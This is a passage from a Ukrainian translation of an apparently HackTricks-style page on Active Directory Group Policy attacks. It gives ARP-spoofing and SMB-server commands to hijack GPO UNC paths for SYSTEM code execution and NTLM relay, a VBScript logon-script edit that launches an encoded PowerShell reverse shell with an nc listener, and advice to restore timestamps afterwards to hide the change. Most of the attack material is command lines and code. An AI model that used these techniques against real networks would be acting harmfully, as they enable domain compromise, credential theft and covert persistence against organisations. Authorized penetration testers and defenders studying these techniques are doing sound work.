  --gpo-guid '{<gpo-guid>}' --target-ou "OU=<TargetOU>,DC=<domain>,DC=<tld>"
```

#### <span class="translation-source-anchor" id="software-installation-unc-hijack---system"></span>Перехоплення UNC-шляху встановлення програмного забезпечення → SYSTEM

Якщо зв’язана GPO розгортає MSI через UNC-шлях, клієнт завантажить його під час **запуску комп’ютера** й установлюватиме від імені **`NT AUTHORITY\SYSTEM`**. Підмінивши вказаний хост і надавши шкідливий MSI за **тим самим спільним ресурсом/шляхом/іменем**, можна перетворити `WriteGPLink` на виконання коду з правами SYSTEM **без зміни SYSVOL**.

Важливі обмеження:

- **Важливий час**: нове посилання буде виявлено під час оновлення політик (зазвичай приблизно через 90 хвилин), але **встановлення програмного забезпечення** зазвичай запускається після **перезавантаження**.
- Windows Installer зазвичай відстежує розгортання за допомогою **`ProductCode`** пакета. Якщо продукт уже встановлено, розгортання може бути пропущено.
- Щоб інсталятор не відхилив пакет, змініть підроблений MSI так, щоб його **`ProductCode`** і **`PackageCode`** збігалися з даними легітимного пакета, на який очікує GPO.
- Старі файли оголошень `.aas` можуть залишатися в `SYSVOL`, тож перед використанням перевірте, чи розгортання досі активне.

```bash
ip addr add <unc_host_ip>/32 dev <iface>
arpspoof-ng -i <iface> -t <victim1>,<victim2> -s <unc_host_ip>
smbserver.py <share> ./payloads -smb2support --interface-address <unc_host_ip> -debug -ts
```

#### <span class="translation-source-anchor" id="drive-map-unc-hijack---ntlm-capture--webdav-relay"></span>Перехоплення UNC-шляху зіставленого диска → перехоплення NTLM / ретрансляція WebDAV

Зіставлення дисків GPP у `Drives.xml` змушують користувачів проходити автентифікацію на налаштованому UNC-шляху під час входу або повторного підключення. Якщо підмінити вказаний хост, можна перехопити **NetNTLMv2**. Якщо навмисно спричинити збій SMB, Windows може повторити спробу через **WebDAV**, надіславши **NTLM через HTTP**, що значно спрощує ретрансляцію до **LDAP(S)**, **AD CS** або **SMB**.

#### <span class="translation-source-anchor" id="logonstartup-script-unc-hijack"></span>Перехоплення UNC-шляху сценарію входу/завантаження

Той самий підхід застосовується до сценаріїв на UNC-шляхах, виявлених у `SYSVOL`:

- **Сценарії входу** зазвичай виконуються в контексті **користувача** .
- **Сценарії запуску** зазвичай виконуються в контексті **комп’ютера / SYSTEM** .

Якщо шлях до сценарію вказує на хост із підмінюваним ім’ям, перенаправте UNC-хост і розмістіть підмінений вміст сценарію в очікуваному місці.

## <span class="translation-source-anchor" id="sysvolnetlogon-logon-script-poisoning"></span>Отруєння сценаріїв входу SYSVOL/NETLOGON

Доступні для запису шляхи в `\\<dc>\SYSVOL\<domain>\scripts\` або `\\<dc>\NETLOGON\` дають змогу змінювати сценарії входу, що виконуються під час входу користувача через GPO. Це забезпечує виконання коду в контексті безпеки користувачів, які входять у систему.

### <span class="translation-source-anchor" id="locate-logon-scripts"></span>Знайдіть сценарії входу
- Перевірте атрибути користувачів на наявність налаштованого сценарію входу:

```powershell
Get-DomainUser -Identity <user> -Properties scriptPath, scriptpath
```

- Проскануйте спільні ресурси домену, щоб виявити ярлики або посилання на сценарії:

```bash
# NetExec spider (authenticated)
netexec smb <dc_fqdn> -u <user> -p <pass> -M spider_plus
```

- Розберіть файли `.lnk`, щоб визначити цілі, що вказують у SYSVOL/NETLOGON (корисний прийом для DFIR, а також для зловмисників без прямого доступу до GPO):

```bash
# LnkParse3
lnkparse login.vbs.lnk
# Example target revealed:
# C:\Windows\SYSVOL\sysvol\<domain>\scripts\login.vbs
```

- BloodHound показує атрибут сценарію входу `scriptPath` об’єкта користувача, якщо він наявний. Сценарії входу, налаштовані через GPO, є окремим посиланням на політику, тому також перевірте відповідну GPO.

### <span class="translation-source-anchor" id="validate-write-access-dont-trust-share-listings"></span>Перевірте доступ на запис (не покладайтеся на список спільних ресурсів)
Автоматизовані інструменти можуть показувати SYSVOL/NETLOGON як доступні лише для читання, навіть якщо конкретний сценарій має інший NTFS ACL. Спершу лише перегляньте цей файл і його батьківський каталог; відповідні ACE типу Allow залишаються можливими, оскільки важливі ефективні права доступу SMB і NTFS, ACE типу Deny та поточний токен:

```powershell
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts\login.vbs' |
  Format-List Owner,AccessToString
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts' |
  Format-List Owner,AccessToString
```

Авторизовану перевірку запису слід спрямувати на конкретний об’єкт і зробити з можливістю відкату, попередньо створивши резервну копію початкового сценарію для подальшого відновлення. Не перезаписуйте робочий сценарій входу лише для перевірки доступу: успішний запис може призвести до його виконання під час наступного входу користувача.

### <span class="translation-source-anchor" id="poison-a-vbscript-logon-script-for-rce"></span>Отруєння сценарію входу VBScript для RCE
Додайте команду, що запускає зворотну оболонку PowerShell (згенеруйте її на revshells.com), і збережіть початкову логіку, щоб не порушити роботу системи:

```vb
' At top of login.vbs
Set cmdshell = CreateObject("Wscript.Shell")
cmdshell.run "powershell -e <BASE64_PAYLOAD>"

' Existing mappings remain
MapNetworkShare "\\\\<dc_fqdn>\\apps", "V"
MapNetworkShare "\\\\<dc_fqdn>\\docs", "L"
```

Запустіть прослуховування на своєму хості й дочекайтеся наступного інтерактивного входу:

```bash
rlwrap -cAr nc -lnvp 443
```

Notes:
- Виконання відбувається з токеном користувача, який входить у систему (не SYSTEM). Область дії визначається зв’язком GPO (OU, сайт, домен), до якого застосовується цей сценарій.
- Після використання відновіть початковий вміст і часові мітки.


## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Зловживання ACL/ACE Active Directory](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces)
- [2] [Привілейовані облікові записи та привілеї токенів](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [3] [BloodHound 1.3 – оновлення шляхів атак ACL](https://wald0.com/?p=112)
- [4] [Перелік ActiveDirectoryRights — Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryrights?view=netframework-4.7.2)
- [5] [Підвищення привілеїв за допомогою ACL в Active Directory](https://blog.fox-it.com/2018/04/26/escalating-privileges-with-acls-in-active-directory/)
- [6] [Пошук привілеїв і привілейованих облікових записів в Active Directory](https://adsecurity.org/?p=3658)
- [7] [Конструктор ActiveDirectoryAccessRule — Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryaccessrule.-ctor?view=netframework-4.7.2#System_DirectoryServices_ActiveDirectoryAccessRule__ctor_System_Security_Principal_IdentityReference_System_DirectoryServices_ActiveDirectoryRights_System_Security_AccessControl_AccessControlType_)
- [8] [BloodyAD — операції з атрибутами AD/UAC у Linux](https://github.com/CravateRouge/bloodyAD)
- [9] [Samba — net rpc (членство в групах)](https://www.samba.org/)
- [10] [HTB Puppy: зловживання ACL в AD, злам Argon2 у KeePassXC і розшифрування DPAPI для отримання прав адміністратора контролера домену](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [11] [TrustedSec — ARP навколо та дізнайтеся: перехоплення UNC-шляхів GPO для виконання коду та ретрансляції NTLM](https://trustedsec.com/blog/arp-around-and-find-out-hijacking-gpo-unc-paths-for-code-execution-and-ntlm-relay)
- [12] [GPOddity: експлуатація GPO Active Directory через ретрансляцію NTLM та інше](https://www.synacktiv.com/publications/gpoddity-exploiting-active-directory-gpos-through-ntlm-relaying-and-more)
- [13] [OU, посміємося? — Petros Koutroumpis](https://labs.withsecure.com/publications/ou-having-a-laugh)
- [14] [OUned.py: експлуатація векторів атак ACL прихованих організаційних підрозділів в Active Directory](https://www.synacktiv.com/publications/ounedpy-exploiting-hidden-organizational-units-acl-attack-vectors-in-active-directory)
- [15] [Імітація легітимних служб Active Directory у мережі: випадок експлуатації GPO](https://synacktiv.com/en/publications/simulating-legitimate-active-directory-services-on-the-network-the-case-of-gpo.html)
- [16] [Synacktiv GPOddity](https://github.com/synacktiv/GPOddity)
- [17] [Synacktiv OUned](https://github.com/synacktiv/OUned)
- [18] [HTB: Hercules — переміщення між OU та зловживання успадкованими ACL](https://0xdf.gitlab.io/2026/09/21/htb-hercules.html)
- [19] [Фільтр SID як межа безпеки між доменами? (Частина 4) — атака GPO на сайті](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [20] [Невидимі сайти: перелік і атаки на сайти Active Directory](https://www.synacktiv.com/en/publications/site-unseen-enumerating-and-attacking-active-directory-sites)
- [21] [New-GPLink — Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/grouppolicy/new-gplink?view=windowsserver2025-ps)
- [22] [GroupPolicyBackdoor](https://github.com/synacktiv/GroupPolicyBackdoor)
- [23] [Get-ADDomainController — Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/activedirectory/get-addomaincontroller?view=windowsserver2025-ps)
- [24] [Область дії групової політики у Windows — Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/group-policy/group-policy-scope)
{{#include ../../../banners/hacktricks-training.md}}
